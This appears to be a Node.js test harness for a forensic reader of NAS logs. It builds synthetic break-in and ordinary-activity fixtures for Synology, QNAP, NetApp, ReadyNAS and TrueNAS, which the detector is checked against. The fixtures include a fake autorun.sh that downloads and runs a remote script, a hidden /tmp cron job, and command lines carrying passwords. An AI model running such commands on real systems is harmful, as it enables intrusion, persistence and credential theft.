// Runs docs/evidence/nas.js in Node on made-up files and prints what it read, as JSON.
// tests/test_evidence_nas.py reads it. Every name, number and address here is made up.
// Usage: node evidence_nas.js <repo> read      every box, telling and ordinary
//        node evidence_nas.js <repo> formats   lines of the other layouts, which files are claimed, and the -wal file
//        node evidence_nas.js <repo> look      what is shown when a file is opened
//        node evidence_nas.js <repo> damaged   cut short, scrambled and hostile files: nothing may hang or crash
//        node evidence_nas.js <repo> large     a large log, pushed a piece at a time
const path = require("path");
const [root, what] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
for (const f of ["nas.js", "nas.make.js", "browser.js", "browser.make.js"]) require(path.resolve(root, "docs", "evidence", f));
// As the worker gets them: from their text alone.
const fromText = (fn) => new Function("return (" + fn.toString() + ")()")();
const R = fromText(window.TRAWL_READERS.nas), M = fromText(window.TRAWL_MAKERS.nas), B = fromText(window.TRAWL_READERS.browser);
const sql = fromText(window.TRAWL_MAKERS.browser).sqlite;

// What the worker hands over as where.sqlite, made from the browser reader.
function sqlite(bytes) {
  const t = B.tables(bytes);
  return t && t.names.map((key) => { const columns = t.columns(key); return { name: t.state.tables.get(key).name, columns, rows: t.rows(key, columns) }; });
}

const at = (text) => Date.parse(text.replace(" ", "T") + "Z") / 1000;
const T = at("2026-03-12 02:00:00"), SECRET = "S3CR3T-NEVER-SHOWN";
const FAR = "203.0.113.7", FAR2 = "198.51.100.9", HOME = "192.168.1.20";
const place = (name, folder) => ({ path: (folder ? folder.replace(/\\/g, "/") + "/" : "") + name, folder: folder || "", name, user: "", created: 0, modified: T + 40 * 86400, sqlite });
const many = (n, make) => Array.from({ length: n }, (_, i) => make(i));
const syn = "dsm\\var\\log\\synolog";

const signedIn = (user, ip, via) => `User [${user}] from [${ip}] logged in successfully via [${via || "DSM"}].`;
const failed = (user, ip) => `User [${user}] from [${ip}] failed to sign in to [DSM] via [password] due to authorization failure.`;
const conn = (t, user, ip, msg) => ({ t, user, ip, msg, protocol: "DSM", token: SECRET });

const FILES = {
  // ---- Synology, a break-in
  synoConn: [place(".SYNOCONNDB", syn), M.synoConn([
    ...many(30, (i) => conn(T + i * 20, "admin", FAR, failed("admin", FAR))),
    conn(T + 700, "admin", FAR, signedIn("admin", FAR)),
    conn(T + 800, "j.example", FAR2, signedIn("j.example", FAR2, "SSH")),
    conn(T + 900, "s.sample", HOME, signedIn("s.sample", HOME))], sql)],
  synoSystem: [place(".SYNOSYSDB", syn), M.synoSystem([
    { t: T + 1000, user: "admin", msg: "User [backup2] was created." },
    { t: T + 1001, user: "admin", msg: "User [backup2] was added to the group [administrators]." },
    { t: T + 1002, user: "admin", msg: "SSH service was enabled." },
    { t: T + 1003, user: "admin", msg: "Auto block was disabled." },
    { t: T + 1004, user: "admin", msg: "Firewall was disabled." },
    { t: T + 1005, user: "admin", msg: "Snapshot [GMT-2026.03.01] of shared folder [photo] was deleted." },
    { t: T + 1006, user: "admin", msg: "Shared folder [public] was changed: guest access was enabled." },
    { t: T + 1007, user: "admin", msg: "Package [Example Tool] was manually installed." },
    { t: T + 1008, user: "admin", msg: "All logs were cleared." },
    { t: T + 1009, user: "SYSTEM", msg: "Antivirus Essential found and quarantined 1 infected file." },
    { t: T + 1010, user: "admin", msg: "Volume [Volume 2] was removed." },
    { t: T + 1011, user: "admin", msg: "User [s.sample] was deleted." }], sql)],
  synoXfer: [place(".SMBXFERDB", syn), M.synoTransfers([
    ...many(400, (i) => ({ t: T + 2000 + i, ip: FAR, user: "admin", cmd: "rename", file: `/photo/2025/img${i}.jpg -> /photo/2025/img${i}.jpg.deadbolt` })),
    { t: T + 2500, ip: FAR, user: "admin", cmd: "create", file: "/photo/README_FOR_DECRYPT.txt" },
    ...many(60, (i) => ({ t: T + 2600 + i, ip: FAR, user: "admin", cmd: "delete", file: `/video/clip${i}.mp4` }))], sql)],
  // ---- Synology, an ordinary month
  synoOrdinaryConn: [place(".SYNOCONNDB", syn), M.synoConn(many(30, (d) => [
    conn(T + d * 86400, "j.example", HOME, signedIn("j.example", HOME)),
    conn(T + d * 86400 + 60, "s.sample", "192.168.1.21", `CIFS client [s.sample] from [192.168.1.21] accessed the shared folder [photo].`),
    ...(d % 7 === 0 ? many(3, (i) => conn(T + d * 86400 + 100 + i, "s.sample", "192.168.1.21", failed("s.sample", "192.168.1.21"))) : [])]).flat(), sql)],
  synoOrdinarySystem: [place(".SYNOSYSDB", syn), M.synoSystem(many(30, (d) => [
    { t: T + d * 86400, msg: "[Local] Backup task [nightly] finished successfully." },
    { t: T + d * 86400 + 1, msg: "Version rotation deleted the oldest backup version of backup task [nightly]." },
    { t: T + d * 86400 + 2, msg: "Scheduled snapshot retention policy deleted snapshot [GMT-2026.02.01] of shared folder [photo]." },
    { t: T + d * 86400 + 3, msg: "Package [Example Media Server] has been successfully updated." },
    { t: T + d * 86400 + 4, msg: "DSM was successfully updated." },
    { t: T + d * 86400 + 5, msg: "Antivirus definitions were updated. No threat was found." },
    { t: T + d * 86400 + 6, msg: "Drive 2 reported a bad sector." },
    { t: T + d * 86400 + 7, user: "admin", msg: "Deleted 3 files from volume 1." },
    { t: T + d * 86400 + 8, msg: "USB device was removed from volumeUSB1." }]).flat(), sql)],
  synoOrdinaryXfer: [place(".SMBXFERDB", syn), M.synoTransfers(many(30, (d) => [
    ...many(1500, (i) => ({ t: T + d * 86400 + i, ip: HOME, user: "backup", cmd: "write", file: `/backup/pc/${i % 2 ? "data" + i + ".v2i" : "set" + i + ".docx.bkp"}` })),
    ...many(100, (i) => ({ t: T + d * 86400 + 2000 + i, ip: HOME, user: "backup", cmd: "delete", file: `/backup/pc/old${i}.bkp` })),
    ...many(20, (i) => ({ t: T + d * 86400 + 3000 + i, ip: HOME, user: "j.example", cmd: "rename", file: `/photo/IMG_${i}.jpg -> /photo/holiday_${i}.jpg` }))]).flat(), sql)],
  synoVersion: [place("VERSION", "dsm\\etc.defaults"), M.synoVersion({ version: "7.2.1", build: "69057", fix: 3 })],
  synoInfo: [place("synoinfo.conf", "dsm\\etc.defaults"), M.synoInfo({ model: "DS920+", secret: SECRET })],
  csv: [place("SynologyLog.csv", ""), M.logCenterCsv([
    { t: T, user: "admin", event: signedIn("admin", FAR) }, { t: T + 5, log: "General", user: "admin", event: 'User [x2] was created, with "quotes", and\na second line.' }, { t: T + 9, user: "admin", event: `password=${SECRET} token: ${SECRET}` }])],
  html: [place("synology_log.html", ""), M.logCenterHtml([{ t: T, user: "admin", event: signedIn("admin", FAR) }, { t: T + 5, user: "admin", event: "Shared folder [drop] was created." }])],
  // ---- QNAP, a break-in
  qnapConn: [place("conn.log", "etc\\logs"), M.qnapConnections([
    ...many(15, (i) => ({ t: T + i * 30, user: "admin", ip: FAR, service: 3, action: 9, resource: "Administration" })),
    { t: T + 600, user: "admin", ip: FAR, service: 3, action: 10, resource: "Administration" },
    ...many(350, (i) => ({ t: T + 700 + i, user: "admin", ip: HOME, service: 1, action: 1, resource: `/Public/file${i}.pdf` }))], sql)],
  qnapEvents: [place("event.log", "etc\\logs"), M.qnapEvents([
    { t: T + 800, user: "admin", ip: FAR, msg: '[Users] Created user "svc".' },
    { t: T + 801, user: "admin", ip: FAR, msg: "[Snapshot] Removed snapshot \"daily-1\" from volume \"DataVol1\"." },
    { t: T + 802, type: 1, msg: "[Malware Remover] Removed high-risk malware." },
    { t: T + 803, user: "admin", ip: FAR, msg: "[Network] Enabled Telnet service." }], sql)],
  autorun: [place("autorun.sh", "share\\flash"), M.lines(["#!/bin/sh", `/mnt/HDA_ROOT/.update/run --password ${SECRET} &`, `wget http://${FAR2}/x -O /tmp/x; sh /tmp/x`])],
  autorunOrdinary: [place("autorun.sh", "share\\flash"), M.lines(["#!/bin/sh", "/share/CACHEDEV1_DATA/.qpkg/Example/start.sh"])],
  crontab: [place("crontab", "etc\\config"), M.lines(["0 3 * * * /sbin/hwclock -s", "*/5 * * * * /mnt/HDA_ROOT/.config/.qos >/tmp/q.log 2>&1", "* * * * * /tmp/.x/kworker >/dev/null 2>&1", "30 1 * * * /usr/bin/curl -s http://127.0.0.1:8080/ping"])],
  crontabOrdinary: [place("crontab", "etc\\config"), M.lines(["0 3 * * * /sbin/hwclock -s", "0 1 * * 0 /etc/init.d/antivirus.sh scan >/tmp/av.log 2>&1", "*/5 * * * * /usr/local/sbin/qsync --check"])],
  qnapSettings: [place("uLinux.conf", "etc\\config"), M.qnapSettings({ model: "TS-453D", version: "5.1.0", build: "20260101", host: "NAS01", serial: "Q000X00001" })],
  qnapCsv: [place("QNAP_connection.csv", ""), M.qnapCsv([{ t: T, user: "admin", ip: FAR, proto: "SSH", action: "Login Success" }, { t: T + 1, user: "j.example", ip: HOME, proto: "SAMBA", action: "Login Success" }])],
  qnapOrdinary: [place("event.log", "etc\\logs"), M.qnapEvents(many(30, (d) => [
    { t: T + d * 86400, msg: "[Hybrid Backup Sync] Backup job \"nightly\" completed." },
    { t: T + d * 86400 + 1, msg: "[Snapshot] Removed expired snapshot by retention policy." },
    { t: T + d * 86400 + 2, msg: "[Malware Remover] Scan completed. No malware was found." },
    { t: T + d * 86400 + 3, msg: "[App Center] Example App was successfully installed and updated." },
    { t: T + d * 86400 + 4, msg: "[Firmware Update] System started to check for new firmware." }]).flat(), sql)],
  // ---- ReadyNAS
  netgear: [place("systemd-journal.log", ""), M.journal([
    ...many(12, (i) => ({ t: T + i * 5, prog: "sshd", msg: `Failed password for root from ${FAR} port 400${i} ssh2` })),
    { t: T + 100, prog: "sshd", msg: `Accepted password for root from ${FAR} port 41000 ssh2` },
    { t: T + 200, prog: "readynasd", msg: "Deleted user s.sample." },
    { t: T + 201, prog: "readynasd", msg: "Snapshot 2026_03_01 of share photo was deleted." },
    { t: T + 202, prog: "readynasd", msg: "SSH service is enabled." }])],
  netgearOrdinary: [place("systemd-journal.log", ""), M.journal(many(30, (d) => [
    { t: T + d * 86400, prog: "sshd", msg: `Accepted publickey for root from ${HOME} port 41000 ssh2: RSA SHA256:abc` },
    { t: T + d * 86400 + 1, prog: "snapperd", msg: "Prune worker deleted snapshot 2026_02_01 of share photo." },
    { t: T + d * 86400 + 2, prog: "systemd", msg: "Started OpenSSH server." },
    { t: T + d * 86400 + 3, prog: "readynasd", msg: "Volume data scrub was completed." }]).flat())],
  // ---- NetApp
  ontap: [place("audit.log", "mroot\\etc\\log\\mlog"), M.ontapAudit([
    { t: T, user: "admin", ip: FAR, command: "Logging in" },
    { t: T + 10, user: "admin", ip: FAR, command: "security login create -user-or-group-name svc -application ssh", status: "Pending" },
    { t: T + 11, user: "admin", ip: FAR, command: "security login create -user-or-group-name svc -application ssh" },
    ...many(5, (i) => ({ t: T + 20 + i, user: "admin", ip: FAR, command: `volume snapshot delete -vserver svm1 -volume vol${i} -snapshot hourly.0` })),
    { t: T + 40, user: "admin", ip: FAR, command: "volume offline -vserver svm1 -volume vol1" },
    { t: T + 41, user: "admin", ip: FAR, command: "vserver audit disable -vserver svm1" }])],
  ontapOrdinary: [place("audit.log", "mroot\\etc\\log\\mlog"), M.ontapAudit(many(30, (d) => [
    { t: T + d * 86400, user: "admin", ip: HOME, command: "Logging in" },
    { t: T + d * 86400 + 1, user: "admin", ip: HOME, command: "volume snapshot create -vserver svm1 -volume vol1 -snapshot nightly" },
    { t: T + d * 86400 + 2, user: "admin", ip: HOME, command: "volume show" }]).flat())],
  ems: [place("EMS-LOG-FILE", ""), M.ontapEms([{ t: T, name: "callhome.arw.activity.seen", severity: "alert", msg: "Call home for ANTI-RANSOMWARE ACTIVITY SEEN on volume vol1." }, { t: T + 1, name: "disk.ioFailed", msg: "Disk 1a.00.1 failed." }])],
  // ---- TrueNAS
  truenas: [place("messages-audit.log", ""), M.truenas([
    { t: T, user: "root", ip: FAR, event: "AUTHENTICATION", svc: "MIDDLEWARE", success: true },
    { t: T + 10, user: "root", ip: FAR, event: "METHOD_CALL", svc: "MIDDLEWARE", data: { method: "pool.snapshot.delete", params: ["tank/photo@auto"] } },
    { t: T + 11, user: "root", ip: FAR, event: "METHOD_CALL", svc: "MIDDLEWARE", data: { method: "user.create", params: [{ username: "svc", password: SECRET }], description: "Create user svc" } },
    ...many(80, (i) => ({ t: T + 20 + i, user: "j.example", ip: HOME, event: "RENAME", data: { src_file: { path: `d/${i}.xlsx` }, dst_file: { path: `d/${i}.xlsx.q9x1` } } }))])],
  truenasOrdinary: [place("messages-audit.log", ""), M.truenas(many(30, (d) => [
    { t: T + d * 86400, user: "j.example", ip: HOME, event: "AUTHENTICATION" },
    { t: T + d * 86400 + 1, user: "j.example", ip: HOME, event: "UNLINK", data: { file: { path: "d/~$a.docx" } } }]).flat())],
};
const read = (key) => R.read(FILES[key][1], FILES[key][0]);

const NOT_OURS = [
  R.read(M.lines(["Mar 12 02:00:00 host sshd[1]: Accepted password for x from 203.0.113.7 port 1 ssh2"]), place("messages", "var\\log")),
  R.read(M.lines(["Date,Time,User,Description", "2026-03-12,02:00:00,x,something"]), place("export.csv", "")),
  R.read(M.lines(["not a database"]), place(".SYNOCONNDB", syn)),
  R.read(sql([{ sql: "CREATE TABLE logs(id INTEGER PRIMARY KEY, text TEXT)", rows: [[1, "x"]] }]), place("app.db", "")),
  R.read(M.lines(["#separator \\x09", "#fields\tts\tuid"]), place("conn.log", "")),
  R.read(new Uint8Array(0), place(".SYNOCONNDB", syn)),
];

if (what === "fixes") {
  const at = (name, folder) => ({ path: name, folder: folder || "", name, user: "", created: 0, modified: T + 40 * 86400, sqlite });
  const events = (text, name, folder) => { const got = R.read(new TextEncoder().encode(text), at(name, folder)); return got ? got.events : []; };
  const head = "Date,Time,Users,Source IP,Computer name,Connection type,Accessed resources,Action\n";
  const row = (i, file, act, day) => `${day || "2026-03-03"},10:${String(i % 60).padStart(2, "0")}:00,anna,192.0.2.20,PC1,SMB,${file},${act}\n`;
  const many = (file, act) => events(head + Array.from({ length: 60 }, (_, i) => row(i, file(1000 + i), act)).join(""), "qnap_conn.csv").map((e) => e.sign);
  const out = {
    moved: many((n) => `/Photos/${n}.RAF`, "Move"), source: many((n) => `/src/${n}.java`, "Rename"), unknown: many((n) => `/a/${n}.zq9x`, "Move"),
    kept: many((n) => `/a/${n}.zq9x -> /b/${n}.zq9x`, "Rename"), given: many((n) => `/a/${n}.docx -> /a/${n}.docx.zq9x`, "Rename"),
  };
  const users = "Level,Date,Time,Users,Source IP,Content\n";
  const made = (...days) => { const got = R.read(new TextEncoder().encode(users + days.map((d, i) => `Info,${d},10:00:00,admin,192.0.2.2,[Users] Created user account [svc${i}]`).join("\n") + "\n"), at("qnap_event.csv")); return [got.events.map((e) => new Date(e.t * 1000).toISOString().slice(0, 10)).sort(), got.notes.filter((n) => /day first/.test(n)).length]; };
  out.dates = { over: made("12/03/2026", "13/03/2026"), american: made("03/12/2026", "03/13/2026"), newest: made("02/04/2026", "12/03/2026", "11/03/2026"), nothing: made("03/04/2026") };
  const said = (m) => events(users + `Info,2026-03-03,10:00:00,admin,192.0.2.2,${m}\n`, "qnap_event.csv").filter((e) => e.sign === "found").length;
  out.scans = ["[Antivirus] Deleted virus scan job Weekly.", "[Antivirus] Added scheduled scan Nightly for virus checks.", "[Antivirus] Scan finished. Infected files: 0", "[Antivirus] Scan finished. 0 threats found.", "[Antivirus] No virus found."].map(said);
  out.finds = ["[Antivirus] Scan finished. Infected files: 3", "[Malware Remover] Removed malware from the system.", "[Antivirus] Scheduled scan Nightly detected a virus."].map(said);
  const cron = (command) => events(`*/15 * * * * ${command}\n`, "crontab", "etc\\config").length;
  out.lock = [cron("/usr/bin/flock -n /tmp/dusg.lock /etc/init.d/nss2_dusg.sh"), cron("/usr/bin/flock -n /var/lock/a.lock /tmp/job.sh")];
  const job = (l) => { const where = at("crontab", "etc\\config"), bytes = new TextEncoder().encode(`*/5 * * * * ${l}\n`); return JSON.stringify([R.read(bytes, where), R.look(bytes, where).view({})]); };
  out.passwords = ["curl -ubackup:Hunter2pw https://example.com/", "curl backup:Hunter2pw@files.example.com/a", "ftpput -u backup -p Hunter2pw 192.0.2.5 a b", "smbclient -U backup%Hunter2pw //192.0.2.5/share", "echo Hunter2pw | sudo -S true"].filter((l) => job(l).includes("Hunter2"));
  out.address = job("/usr/bin/mail SMTP:someone@example.com; date -u +%H:%M").includes("hidden");
  const note = (file, act) => events(head + row(0, file, act), "qnap_conn.csv").filter((e) => e.sign === "ransom-note").length;
  out.notes = [note("/share/!!!READ_ME.txt", "Delete"), note("/share/IT/HowToBackup.txt", "Write"), note("/share/!!!READ_ME.txt", "Write"), note("/share/HOW_TO_BACK_FILES.txt", "Write")];
  process.stdout.write(JSON.stringify(out), () => process.exit(0));
} else if (what === "read") {
  const results = {};
  for (const key of Object.keys(FILES)) results[key] = read(key);
  const knows = {};
  for (const p of [`${syn}\\.synoconndb`, "x\\dsm\\var\\log\\synolog\\.smbxferdb", "etc\\logs\\conn.log", "conn.log", "etc\\config\\ulinux.conf", "a\\etc\\config\\crontab", "autorun.sh", "systemd-journal.log", "audit-mlog-txt", "dsm\\etc.defaults\\version",
    "var\\log\\messages", "var\\log\\auth.log", "etc\\crontab", "var\\log\\audit\\audit.log", "history", "windows\\system32\\winevt\\logs\\security.evtx", "system_log.csv", "var\\log\\syslog", "version", "audit-mlog-txt.gz"]) knows[p] = R.knows(p);
  const bundles = [["dsm/var/log/messages", "dsm/etc.defaults/synoinfo.conf"], ["x/etc/config/uLinux.conf"], ["systemd-journal.log", "volume.log"], ["ixdiagnose/plugins/x.json"], ["mroot/etc/log/ems"], ["var/log/messages", "etc/passwd"]].map(R.bundle);
  // The same logs with Windows line ends, a byte order mark, and as UTF-16.
  const variants = {};
  for (const key of ["csv", "netgear", "ontap"]) {
    const [where, bytes] = FILES[key], text = new TextDecoder().decode(bytes).replace(/\n/g, "\r\n");
    const wide = new Uint8Array(2 + text.length * 2);
    wide.set([255, 254]);
    for (let i = 0; i < text.length; i++) { const c = text.charCodeAt(i); wide[2 + i * 2] = c & 255; wide[3 + i * 2] = c >> 8; }
    variants[key] = [R.read(new TextEncoder().encode("\ufeff" + text), where), R.read(wide, where)].map((r) => r.events);
  }
  // Something far too odd to be a web page's table.
  R.read(M.lines(["<table><tr><th>Time</th><th>User</th><th>Event</th></tr>" + "</tr".repeat(300000)]), place("synology_log.html", ""));
  process.stdout.write(JSON.stringify({ results, knows, bundles, variants, notOurs: NOT_OURS }), () => process.exit(0));
} else if (what === "formats") {
  const q = (kind, rest, tail) => `<30>Mar 12 02:00:0${tail || 0} nas01 qulogd[9]: ${kind} log: ${rest}`;
  const who = (u, ip) => `Users: ${u}, Source IP: ${ip}, Computer name: pc1`;
  const veeam = (id, extra, text) => `2026-03-12T02:00:00+00:00 <14> bk01 Veeam_MP [categoryId=0 instanceId=${id} ${extra} VbrHostName="bk01" VbrVersion="13.0.0.1" Version="1" Description="${text}"]`;
  const person = 'UserName="EXAMPLE\\j.example"';
  const onefs = (op, ...rest) => `<30>1 2026-03-12T02:00:00+00:00 isi-1(id1) audit_protocol 51 - - S-1-5-21-1-2-3-1001|10|System|36|${FAR}|SMB|${op}|${rest.join("|")}`;
  const texts = {
    qnap: [q("conn", `${who("admin", FAR)}, Connection type: HTTPS, Accessed resources: ---, Action: Login Success` + q("conn", `${who("admin", FAR)}, Connection type: HTTPS, Accessed resources: ---, Action: Login Success`, 1)),
      q("event", `${who("admin", FAR)}, Application: Users, Category: General, Content: [Users] Changed the password of user "j.example".`, 2),
      q("event", `Users: ---, Source IP: ---, Computer name: ---, Application: Storage, Category: Snapshot, Content: [Storage] Deleted snapshot "daily-1". Volume: DataVol1.`, 3),
      q("event", `${who("admin", FAR)}, Application: Storage, Category: Snapshot, Content: [Storage] Deleted snapshot "daily-2". Volume: DataVol1, Reason: none.`, 4)],
    synology: [`<14>Mar 12 02:00:00 DS920 System SYSTEM:#011Host [${FAR}] was blocked via [SSH].`,
      "<14>Mar 12 02:00:01 DS920 Connection: User [admin] from [198.51.100.9] logged in successfully via [SSH].",
      "<14>Mar 12 02:00:02 DS920 System admin:#011User [x1] was added the group [administrators].",
      "<14>Mar 12 02:00:03 DS920 System admin:#011System successfully deleted User [s.sample].",
      `<14>Mar 12 02:00:04 DS920 WinFileService Event: rename, Path: /photo/a.jpg -> /photo/a.jpg.deadbolt, File/Folder: File, Size: 1 MB, User: admin, IP: ${FAR}`,
      `<14>Mar 12 02:00:05 DS920 WinFileService Event: write, Path: /photo/README_FOR_DECRYPT.txt, File/Folder: File, Size: 1 KB, User: admin, IP: ${FAR}`],
    veeam: [veeam(28200, person, "Backup repository vault-a has been deleted."), veeam(10050, 'UserName="NT AUTHORITY\\SYSTEM"', "VM 'vm1' restore point has been removed."),
      veeam(10050, person, "VM 'vm1' restore point has been deleted."), veeam(42400, person, "Four-eyes authorization has been disabled by EXAMPLE\\j.example."),
      veeam(44001, `SourceIpAddress="${FAR}"`, "Token request was denied: an authentication has failed."), veeam(41800, `Endpoint="${FAR}:5000" ${person}`, "Failed attempt to delete backup."),
      veeam(190, "", "Backup job 'nightly' finished with Success.")],
    onefs: [onefs("DELETE", "SUCCESS", "FILE", "1", "/ifs/data/a.docx"), onefs("RENAME", "SUCCESS", "FILE", "2", "/ifs/data/b.docx", "/ifs/data/b.docx.deadbolt"),
      onefs("LOGON", "SUCCESS", "x"), onefs("OPEN", "SUCCESS", "0x1", "3", "FILE", "OPENED", "/ifs/data/c.docx")],
    pure: [`<14>Mar 12 02:00:00 array1-ct0 purity.audit: [100] purevol eradicate vol1. User: 'j.example' Location '${FAR}'`,
      "<14>Mar 12 02:00:01 array1-ct0 purity.audit: [101] purevol list. User: 'j.example' Location '192.168.1.20'"],
    ontap: [`2026-03-12T02:00:00Z cluster-01 [kern_audit:info:3903] 8503e8 :: cluster-01:ssh :: ${FAR}:40000 :: cluster-01:admin :: Login Attempt :: Error: Authentication failed.`],
    logcenter: M.logCenterCsv([{ t: T, user: "admin", event: signedIn("admin", FAR) }]),
    logcenterFailed: M.logCenterCsv([{ t: T, user: "admin", event: failed("admin", FAR) }]),
    qnapcsv: M.qnapCsv([{ t: T, user: "admin", ip: FAR, proto: "SSH", action: "Login Success" }]),
    truenas: M.truenas([{ t: T, user: "j.example", ip: HOME, event: "CREATE", data: { parameters: { CreateDisposition: "OPEN" }, file: { path: "d/!!!README.txt" } } }]),
  };
  const out = { formats: {}, mine: {}, others: {} };
  for (const [key, lines] of Object.entries(texts)) {
    const bytes = lines instanceof Uint8Array ? lines : M.lines(lines);
    out.formats[key] = R.read(bytes, place(key + ".log", ""));
    out.mine[key] = R.mine(bytes);
  }
  for (const [key, lines] of Object.entries({
    sshd: ["Mar 12 02:00:00 host sshd[1]: Accepted password for x from 203.0.113.7 port 1 ssh2"],
    words: ["The user [x] logged in. A shared folder was made on the NAS. Snapshot deleted.", "conn log: see the manual"],
    list: ["Name,Size,Modified", "audit_protocol.log,10,2026-01-01", "purity.audit,5,2026-01-01"],
    brackets: ["[app:db.open:error]: could not open"],
    table: ["Type,Date,Time,User,Source,Text", "Information,2026-03-12,02:00:00,x,203.0.113.7,User x from the office logged in"],
    json: ['{"events": "@cee:{\\"TNAUDIT\\": 1}"}'],
    settings: ["[System]", "Model = TS-453D"],
  })) out.others[key] = R.mine(M.lines(lines));
  out.others.empty = R.mine(new Uint8Array(0));
  out.mine.database = R.mine(FILES.qnapConn[1]) && R.mine(FILES.synoXfer[1]);
  out.others.database = R.mine(FILES.synoConn[1]);
  // A -wal file made by hand: the newer copy of the second page is put over the first one.
  const small = (user) => M.synoConn([conn(T, user, FAR, signedIn(user, FAR))], sql);
  const before = small("before1"), after = small("after22"), size = (before[16] << 8) | before[17] || 65536;
  const changed = [];
  for (let at = 0; at < after.length; at += size) if (!Buffer.from(after.subarray(at, at + size)).equals(Buffer.from(before.subarray(at, at + size)))) changed.push(at / size + 1);
  const wal = new Uint8Array(32 + (changed.length + 1) * (24 + size)), put = (at, n) => { wal[at] = n >>> 24; wal[at + 1] = (n >>> 16) & 255; wal[at + 2] = (n >>> 8) & 255; wal[at + 3] = n & 255; };
  put(0, 0x377f0682); put(8, size); put(16, 11); put(20, 22);
  changed.forEach((page, i) => { const at = 32 + i * (24 + size); put(at, page); if (i === changed.length - 1) put(at + 4, after.length / size); put(at + 8, 11); put(at + 12, 22); wal.set(after.subarray((page - 1) * size, page * size), at + 24); });
  // A frame left from before the file was last started again is not used.
  const stale = 32 + changed.length * (24 + size);
  put(stale, 1); put(stale + 4, 1); put(stale + 8, 1); put(stale + 12, 2);
  out.wal = [R.read(before, FILES.synoConn[0]).events[0].who, R.read(before, { ...FILES.synoConn[0], wal }).events[0].who, R.read(before, { ...FILES.synoConn[0], wal: wal.subarray(0, 100) }).events[0].who];
  process.stdout.write(JSON.stringify(out), () => process.exit(0));
} else if (what === "look") {
  const out = {};
  for (const key of ["synoConn", "synoXfer", "qnapEvents", "csv", "html", "autorun", "synoInfo", "netgear", "ontap"]) {
    const opened = R.look(FILES[key][1], FILES[key][0]);
    out[key] = opened.view({ limit: 1000 });
  }
  out.searched = R.look(FILES.synoConn[1], FILES.synoConn[0]).view({ q: "s.sample", sort: "c1", desc: false });
  process.stdout.write(JSON.stringify(out), () => process.exit(0));
} else if (what === "damaged") {
  let n = 0, seed = 7;
  const random = (most) => (seed = (seed * 48271) % 2147483647) % most;
  const hostile = [M.lines(['"'.repeat(100000)]), M.lines(["Time,User,Event", '2026-01-01 00:00:00,x,"' + "a\n".repeat(50000)]), M.lines(["<table><tr>" + "<td>".repeat(50000)]), new Uint8Array(3 << 20).fill(65),
    M.lines(["Mar 12 02:00:00 h readynasd[1]: " + "user [".repeat(5000), "[".repeat(100000), "password=".repeat(2000)]), Uint8Array.from({ length: 5000 }, () => random(256))];
  const attempt = (bytes, where) => {
    n++;
    for (const run of [() => R.read(bytes, where), () => { const o = R.look(bytes, where); if (o) o.view({ q: "a" }); }]) {
      try { run(); } catch (e) { if (!/^[A-Z][^\n]{5,200}\.$/.test(e.message)) throw e; }
    }
  };
  for (const key of Object.keys(FILES)) {
    const [where, whole] = FILES[key], bytes = whole.length > 200000 ? whole.subarray(0, 200000) : whole;
    for (const cut of [1, 16, 101, 4096, bytes.length >> 1, bytes.length - 1]) attempt(bytes.slice(0, cut), where);
    for (let i = 0; i < 6; i++) { const b = bytes.slice(); for (let k = 0; k < 40; k++) b[random(b.length)] = random(256); attempt(b, where); }
  }
  for (const bytes of hostile) for (const name of ["systemd-journal.log", "synology_log.csv", "synology_log.html", "autorun.sh", ".SYNOCONNDB", "audit-mlog-txt"]) attempt(bytes, place(name, ""));
  process.stdout.write(JSON.stringify({ tried: n }), () => process.exit(0));
} else if (what === "large") {
  const bytes = M.journal(many(200000, (i) => ({ t: T + i, prog: "sshd", msg: `Failed password for root from ${FAR} port 40000 ssh2` })));
  const began = Date.now(), into = R.open(place("systemd-journal.log", ""));
  for (let i = 0; i < bytes.length; i += 70001) into.push(bytes.subarray(i, i + 70001));
  const got = into.end();
  process.stdout.write(JSON.stringify({ size: bytes.length, records: got.records, events: got.events, seconds: (Date.now() - began) / 1000 }), () => process.exit(0));
}
